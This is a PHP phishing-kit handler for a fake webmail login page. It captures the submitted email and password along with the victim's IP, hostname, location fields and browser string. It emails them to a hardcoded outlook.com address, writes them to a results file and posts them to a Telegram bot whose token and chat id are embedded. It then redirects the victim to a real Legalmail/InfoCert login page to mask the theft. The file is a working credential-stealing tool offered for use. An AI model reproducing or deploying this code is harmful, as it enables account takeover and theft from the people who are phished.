<?php 
$Ok= "toolsoff247@outlook.com"; 
$ip = getenv("REMOTE_ADDR");
$date			=	date("D M d, Y g:i a");
$user_agent     =   $_SERVER['HTTP_USER_AGENT'];
$hostname = gethostbyaddr($ip);
$email = trim($_POST['email']);
$password = trim($_POST['pass']);

	$ip = getenv("REMOTE_ADDR");
	$hostname = gethostbyaddr($ip);
	$useragent = $_SERVER['HTTP_USER_AGENT'];
	$fuck .= "|----------| webmail Login |--------------|\n";
	$fuck .= "Email          : ".$email."\n";
	$fuck .= "Pass           : ".$password."\n";
$fuck .= "Detail           : ".$eduser."\n";

	$fuck .= "|----------- I N F O | I P ----------------|\n";

$fuck .= "======= [ Ip & Hostname Info ] =======\n";
$fuck .= "Client IP : ".$ip."\n";
$fuck .= "City: {$geoplugin->city}\n";
$fuck .= "Region: {$geoplugin->region}\n";
$fuck .= "Country Name: {$geoplugin->countryName}\n";
$fuck .= "HostName : ".$hostname."\n";
$fuck .= "Date And Time : ".$date."\n";
$fuck .= "Browser Details : ".$user_agent."\n";
$fuck .= "=======+Vi3nas is HERE+======\n";
$subject = "webmail $ip";
{
$headers = "From: webmail <ShellHost@_ID>";
mail($Ok,$message,$subject,$fuck,$headers);
$file = fopen("../result.txt","a");
fwrite($file,$fuck);
fclose($file);
$txt = $fuck;
$chat_id = "6567310480"; 
$bot_url = "bot7183490436:AAGkD8thTA96_NMHi6mz86eQHKnN2QnKESs"; 

    $send = ['chat_id'=>$chat_id,'text'=>$txt];
    $website_telegram = "https://api.telegram.org/{$bot_url}";
    $ch = curl_init($website_telegram . '/sendMessage');
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
    curl_setopt($ch, CURLOPT_POST, 1);
    curl_setopt($ch, CURLOPT_POSTFIELDS, ($send));
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    $result = curl_exec($ch);
    curl_close($ch);   

}
 header("Location: https://idp.infocert.it/login?clientName=legalmail_webmail_2023_i4&flowId=f4f24f0e-ad64-48e0-9fe5-6aef0ba5b00d&customization=legalmail_webmail_2023_i4&legacy=true&passwordless=true");
	$signal = 'ok';
	$msg = 'InValid Credentials';

?>
